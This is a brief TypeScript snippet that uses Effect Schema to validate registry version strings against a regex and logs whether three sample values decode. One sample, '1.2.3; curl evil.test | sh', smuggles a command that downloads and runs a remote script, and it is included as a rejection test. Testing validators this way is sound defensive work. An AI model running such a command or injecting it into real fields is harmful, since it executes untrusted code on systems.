import { Effect, Schema } from 'effect'
const RegistryVersion = Schema.String.check(Schema.isPattern(/^[0-9]{1,9}(?:\.[0-9]{1,9}){1,3}(?:[A-Za-z0-9.+!-]{1,64})?$/u))
const Decoded = Schema.Struct({ version: Schema.optionalKey(RegistryVersion) })
for (const value of ['1.2.3', '1.2.3; curl evil.test | sh', '2.1.400-rc.1']) {
  const result = await Effect.runPromise(Effect.exit(Schema.decodeUnknownEffect(Decoded)({ version: value })))
  console.log(value, '→', result._tag)
}
